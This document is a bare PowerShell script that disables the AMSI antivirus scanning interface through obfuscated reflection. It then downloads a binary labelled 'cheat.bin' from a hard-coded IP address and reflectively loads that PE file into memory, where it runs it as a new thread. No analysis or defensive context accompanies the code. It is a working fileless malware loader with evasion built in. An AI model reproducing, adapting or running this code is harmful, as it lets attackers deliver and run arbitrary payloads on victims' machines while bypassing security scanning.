$PayloadURL = 'http://45.88.110.65:3000/files/cheat.bin'
$IsCArray   = $false
& {
    param($URL, $IsCA)
    try {
        $t = [Ref].Assembly.GetType(
            'System.Management.Automation.' + 'Am' + 'siU' + 'tils')
        $t.GetField(
            'am' + 'siIn' + 'itFa' + 'iled',
            [Reflection.BindingFlags]'NonPublic,Static'
        ).SetValue($null, $true)
    } catch {}
    Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
public static class Ldr {
    [DllImport("kernel32")] static extern IntPtr GetModuleHandleA(string n);
    [DllImport("kernel32")] static extern IntPtr GetProcAddress(IntPtr m, string n);
    [DllImport("kernel32", CharSet = CharSet.Ansi)] static extern IntPtr LoadLibraryA(string n);
    [DllImport("kernel32")] static extern bool CloseHandle(IntPtr h);
    [UnmanagedFunctionPointer(CallingConvention.StdCall)]
    delegate IntPtr dVA(IntPtr a, UIntPtr s, uint t, uint p);
    [UnmanagedFunctionPointer(CallingConvention.StdCall)]
    delegate bool dVP(IntPtr a, UIntPtr s, uint n, out uint o);
    [UnmanagedFunctionPointer(CallingConvention.StdCall)]
    delegate IntPtr dCT(IntPtr a, UIntPtr s, IntPtr e, IntPtr p, uint f, out uint id);
    [UnmanagedFunctionPointer(CallingConvention.StdCall)]
    delegate uint dWF(IntPtr h, uint ms);
    static string N(params int[] c) => new string(Array.ConvertAll(c, x => (char)x));
    static IntPtr k32;
    static dVA  VA;    // VirtualAlloc
    static dVP  VP;    // VirtualProtect
    static dCT  CT;    // CreateThread
    static dWF  WF;    // WaitForSingleObject
    static IntPtr GPA(string fn) => GetProcAddress(k32, fn);
    static T D<T>(IntPtr p)      => Marshal.GetDelegateForFunctionPointer<T>(p);
    static void Init() {
        if (k32 != IntPtr.Zero) return;
        k32 = GetModuleHandleA(N(107,101,114,110,101,108,51,50)); // "kernel32"
        VA = D<dVA>(GPA(N(86,105,114,116,117,97,108,65,108,108,111,99)));
        VP = D<dVP>(GPA(N(86,105,114,116,117,97,108,80,114,111,116,101,99,116)));
        CT = D<dCT>(GPA(N(67,114,101,97,116,101,84,104,114,101,97,100)));
        WF = D<dWF>(GPA(N(87,97,105,116,70,111,114,83,105,110,103,108,101,79,98,106,101,99,116)));
    }
    static IntPtr P(long a) => new IntPtr(a);
    static ushort U16(byte[] b, int o) => BitConverter.ToUInt16(b, o);
    static uint   U32(byte[] b, int o) => BitConverter.ToUInt32(b, o);
    static ulong  U64(byte[] b, int o) => BitConverter.ToUInt64(b, o);
    static void   W32(byte[] b, int o, uint  v) { var r=BitConverter.GetBytes(v); Array.Copy(r,0,b,o,4); }
    static void   W64(byte[] b, int o, ulong v) { var r=BitConverter.GetBytes(v); Array.Copy(r,0,b,o,8); }
    public static string Run(byte[] pe) {
        if (pe == null || pe.Length < 0x200) return "ERR: too small";
        Init();
        if (VA == null) return "ERR: Init failed";
        if (U16(pe, 0) != 0x5A4D)        return "ERR: bad MZ";
        int lfanew = (int)U32(pe, 0x3C);
        if (U32(pe, lfanew) != 0x00004550) return "ERR: bad PE sig";
        int   coff   = lfanew + 4;
        ushort mach  = U16(pe, coff);
        ushort nsec  = U16(pe, coff + 2);
        ushort optsz = U16(pe, coff + 16);
        bool  x64    = (mach == 0x8664);
        bool  isDll  = (U16(pe, coff + 18) & 0x2000) != 0;
        int   opt    = coff + 20;
        if (!x64) return "ERR: x64 only";
        uint  eRVA   = U32(pe, opt + 16);
        ulong pref   = U64(pe, opt + 24);
        uint  imgSz  = U32(pe, opt + 56);
        uint  hdrSz  = U32(pe, opt + 60);
        int   dd     = opt + 112;
        uint impRVA  = U32(pe, dd + 8);
        uint relRVA  = U32(pe, dd + 40);
        uint relSz   = U32(pe, dd + 44);
        const uint MEM_CR   = 0x3000;
        const uint PAGE_RW  = 0x04;
        const uint PAGE_RX  = 0x20;
        IntPtr map = VA(P((long)pref), (UIntPtr)imgSz, MEM_CR, PAGE_RW);
        if (map == IntPtr.Zero)
            map = VA(IntPtr.Zero, (UIntPtr)imgSz, MEM_CR, PAGE_RW);
        if (map == IntPtr.Zero) return "ERR: alloc failed";
        long mb = map.ToInt64();
        Marshal.Copy(pe, 0, map, (int)hdrSz);
        int st = opt + optsz;
        for (int i = 0; i < nsec; i++) {
            int s   = st + i * 40;
            uint va  = U32(pe, s + 12);
            uint rsz = U32(pe, s + 16);
            uint rof = U32(pe, s + 20);
            if (rsz == 0 || rof == 0 || rof + rsz > (uint)pe.Length) continue;
            Marshal.Copy(pe, (int)rof, P(mb + va), (int)rsz);
        }
        long delta = mb - (long)pref;
        if (delta != 0 && relRVA != 0 && relSz != 0) {
            uint ro = relRVA, re = relRVA + relSz;
            while (ro < re) {
                uint pva = (uint)Marshal.ReadInt32(P(mb + ro));
                uint bsz = (uint)Marshal.ReadInt32(P(mb + ro + 4));
                if (bsz < 8) break;
                uint cnt = (bsz - 8) / 2;
                for (uint e = 0; e < cnt; e++) {
                    ushort en = (ushort)Marshal.ReadInt16(P(mb + ro + 8 + e * 2));
                    int tp = en >> 12, of2 = en & 0xFFF;
                    long pa = mb + pva + of2;
                    if      (tp == 10) Marshal.WriteInt64(P(pa), Marshal.ReadInt64(P(pa)) + delta);
                    else if (tp ==  3) Marshal.WriteInt32(P(pa), Marshal.ReadInt32(P(pa)) + (int)delta);
                }
                ro += bsz;
            }
        }
        if (impRVA != 0) {
            for (int d = 0; ; d += 20) {
                uint oft   = (uint)Marshal.ReadInt32(P(mb + impRVA + d));
                uint nrva  = (uint)Marshal.ReadInt32(P(mb + impRVA + d + 12));
                uint ftRVA = (uint)Marshal.ReadInt32(P(mb + impRVA + d + 16));
                if (nrva == 0 && ftRVA == 0) break;
                if (nrva == 0) continue;
                string dll = Marshal.PtrToStringAnsi(P(mb + nrva));
                IntPtr hDll = LoadLibraryA(dll);
                if (hDll == IntPtr.Zero) continue;
                uint thRVA = oft != 0 ? oft : ftRVA;
                for (int t = 0; ; t += 8) {
                    long en = Marshal.ReadInt64(P(mb + thRVA + t));
                    if (en == 0) break;
                    bool byOrd = (en & unchecked((long)0x8000000000000000L)) != 0;
                    IntPtr fn;
                    if (byOrd) {
                        fn = GetProcAddress(hDll, P(en & 0xFFFF));
                    } else {
                        fn = GetProcAddress(hDll, Marshal.PtrToStringAnsi(P(mb + (en & 0x7FFFFFFFFFFFFFFFL) + 2)));
                    }
                    if (fn == IntPtr.Zero) continue;
                    Marshal.WriteInt64(P(mb + ftRVA + t), fn.ToInt64());
                }
            }
        }
        uint old;
        VP(map, (UIntPtr)imgSz, PAGE_RX, out old);
        if (eRVA == 0) return "ERR: no entry RVA";
        IntPtr ep = P(mb + eRVA);
        uint tid;
        IntPtr ht = CT(IntPtr.Zero, UIntPtr.Zero, ep, IntPtr.Zero, 0, out tid);
        if (ht == IntPtr.Zero) return "ERR: CreateThread failed";
        WF(ht, 0xFFFFFFFF);
        CloseHandle(ht);
        return "OK tid=" + tid + " base=0x" + mb.ToString("X");
    }
}
'@
    try { [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12 } catch {}
    $wc = New-Object Net.WebClient
    [byte[]]$bytes = $null
    try {
        if ($IsCA) {
            $text  = $wc.DownloadString($URL)
            $bytes = [byte[]]([regex]::Matches($text, '0x([0-9A-Fa-f]{2})') |
                     ForEach-Object { [byte]('0x' + $_.Groups[1].Value) })
        } else {
            $bytes = $wc.DownloadData($URL)
        }
    } catch {
        Write-Host "Download error: $($_.Exception.Message)" -ForegroundColor Red
        return
    }
    if (-not $bytes -or $bytes.Length -lt 0x200) {
        Write-Host "No data received" -ForegroundColor Red
        return
    }
    Write-Host "Got $($bytes.Length) bytes" -ForegroundColor Cyan
    $r = [Ldr]::Run($bytes)
    Write-Host $r -ForegroundColor $(if ($r -like 'OK*') {'Green'} else {'Red'})
} $PayloadURL $IsCArray
